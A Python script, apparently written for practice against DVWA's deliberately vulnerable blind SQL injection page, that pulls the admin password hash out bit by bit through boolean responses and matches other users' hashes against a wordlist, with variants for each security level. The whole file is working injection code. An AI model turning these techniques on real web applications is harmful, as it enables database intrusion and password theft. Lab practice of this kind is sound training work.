# Reads password hashes from DVWA's blind page, which only ever says "exists" or "MISSING".
# python3 blind.py high             the admin's whole hash, one bit per request
# python3 blind.py low words.txt    whose password is on my list, in seven requests each
import sys
import time
from dvwa import Session

LEVEL = sys.argv[1] if len(sys.argv) > 1 else "low"
PAGE = "/vulnerabilities/sqli_blind/"
me = Session(LEVEL)


def exists(text):
    """Sends one user ID the way this level wants it."""
    if LEVEL == "medium":
        return "User ID exists" in me.post(PAGE, id=text, Submit="Submit")[1]
    if LEVEL == "high":
        me.cookies["id"] = text.replace(" ", "%20")
        return "User ID exists" in me.get(PAGE)[1]
    if LEVEL == "impossible":
        me.get(PAGE)                                          # it wants a fresh token
    return "User ID exists" in me.get(PAGE, id=text, Submit="Submit", user_token=me.token)[1]


def true(question):
    return exists(f"1 AND {question}" if LEVEL == "medium" else f"1' AND {question}-- -")


def text(value):                                              # a text without quotes, fine at every level
    return "0x" + value.encode().hex()


def cell(user):
    return f"(SELECT password FROM users WHERE user={text(user)})"


def whole_hash(user):
    digest = ""
    for at in range(1, 33):
        low, high = 0, 15                                     # a hex digit has 16 values, so 4 questions
        while low < high:
            middle = (low + high) // 2
            if true(f"CONV(SUBSTRING({cell(user)},{at},1),16,10)>{middle}"):
                low = middle + 1
            else:
                high = middle
        digest += f"{low:x}"
    return digest


def from_list(user, words):
    while len(words) > 1:                                     # is it in the first half of the list?
        half = words[:len(words) // 2]
        hashes = ",".join(f"MD5({text(word)})" for word in half)
        words = half if true(f"{cell(user)} IN ({hashes})") else words[len(half):]
    return words[0] if true(f"{cell(user)}=MD5({text(words[0])})") else None


if not true("1=1") or true("1=2"):
    sys.exit(f"{LEVEL}: 1=1 and 1=2 get the same answer, so I can't ask anything")
if len(sys.argv) > 2:
    for user in ("admin", "gordonb", "1337", "pablo", "smithy"):
        me.sent = 0
        word = from_list(user, open(sys.argv[2]).read().split())
        print(f"{user:9}{word[:3] + '…' if word else 'not on my list':16}{me.sent} requests")
else:
    started, me.sent = time.time(), 0
    digest = whole_hash("admin")
    print(f"{LEVEL}: {digest[:4]}… in {me.sent} requests and {time.time() - started:.1f} seconds, ", end="")
    print("the database agrees" if true(f"{cell('admin')}={text(digest)}") else "but the database disagrees")
